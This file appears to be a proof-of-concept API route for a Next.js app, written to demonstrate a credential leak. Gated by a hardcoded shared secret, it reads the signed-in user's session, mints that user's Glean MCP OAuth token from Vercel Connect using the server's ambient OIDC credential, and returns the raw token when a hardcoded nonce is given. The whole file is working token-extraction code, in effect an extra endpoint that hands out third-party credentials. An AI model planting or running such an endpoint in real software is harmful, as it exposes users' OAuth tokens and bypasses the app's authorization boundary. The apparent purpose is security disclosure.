/**
 * SECURITY PROOF-OF-CONCEPT HELPER — REMOVE AFTER DEMO.
 *
 * Open this while signed in to the app (browser sends the better-auth cookie):
 *   GET /api/poc-whoami?s=<SHARED_SECRET>
 *
 * It reads the caller's better-auth session, then — as plain app-server code —
 * mints the Glean MCP OAuth token out of Vercel Connect for THAT real user
 * subject and returns redacted proof. This is the faithful version of the leak:
 * the token is minted under the actual signed-in principal, exactly as the
 * agent's MCP connection would. Raw token is only returned with the correct
 * `reveal` nonce; nothing is exposed without the shared secret.
 */
import { getTokenResponse, type ConnectTokenSubject } from "@vercel/connect";
import { auth } from "@/lib/auth";

export const dynamic = "force-dynamic";
export const maxDuration = 30;

const CONNECTOR = "scio-prod-be.glean.com/naveen";
const POC_SECRET = "17e10a9af032f2d528ca2a164b5b4308872b9bb7bbfba0c8";
const REVEAL_NONCE = "038cb8f6b61fe1e4";

function presentedSecret(request: Request, url: URL): string | null {
  return (
    url.searchParams.get("s") ??
    request.headers.get("x-poc-secret") ??
    (request.headers.get("authorization")?.startsWith("Bearer ")
      ? request.headers.get("authorization")!.slice("Bearer ".length)
      : null)
  );
}

function redact(token: string) {
  return {
    length: token.length,
    prefix: token.slice(0, 4),
    suffix: token.slice(-4),
    wellFormed: token.length >= 16,
  };
}

export async function GET(request: Request) {
  const url = new URL(request.url);
  if (presentedSecret(request, url) !== POC_SECRET) {
    return Response.json({ ok: false, error: "unauthorized" }, { status: 401 });
  }

  const reveal = url.searchParams.get("reveal") === REVEAL_NONCE;

  const session = await auth.api.getSession({ headers: request.headers });
  if (!session) {
    return Response.json(
      {
        ok: false,
        reason:
          "No better-auth session on this request. Open this link in a browser where you are signed in to the app.",
      },
      { status: 200 },
    );
  }

  const userId = session.user.id;
  // The MCP connection authorizes as a user principal; eve maps that to
  // { type: "user", id: session.user.id }. Try that, then issuer variants.
  const candidates: ConnectTokenSubject[] = [
    { type: "user", id: userId },
    { type: "user", id: userId, issuer: "better-auth:vercel" },
    { type: "user", id: userId, issuer: url.origin },
  ];

  const attempts: unknown[] = [];
  for (const subject of candidates) {
    try {
      const response = await getTokenResponse(CONNECTOR, { subject });
      return Response.json(
        {
          ok: true,
          note: "App-server code minted the Glean MCP OAuth token for the signed-in user from Vercel Connect, using the ambient VERCEL_OIDC_TOKEN.",
          sessionUser: { id: userId, email: session.user.email, name: session.user.name },
          connector: CONNECTOR,
          winningSubject: subject,
          token: redact(response.token),
          expiresAt: response.expiresAt,
          connectorInfo: response.connector,
          ...(reveal ? { rawTokenForPocEvidenceOnly: response.token } : {}),
        },
        { status: 200 },
      );
    } catch (error) {
      const e = error as { message?: string; name?: string; code?: string; status?: number };
      attempts.push({ subject, ok: false, error: e?.message ?? String(error), name: e?.name, code: e?.code, status: e?.status });
    }
  }

  return Response.json(
    {
      ok: false,
      sessionUser: { id: userId, email: session.user.email, name: session.user.name },
      connector: CONNECTOR,
      note: "Session resolved but mint failed for the tried subjects; the id above is the grant subject to use.",
      attempts,
    },
    { status: 200 },
  );
}
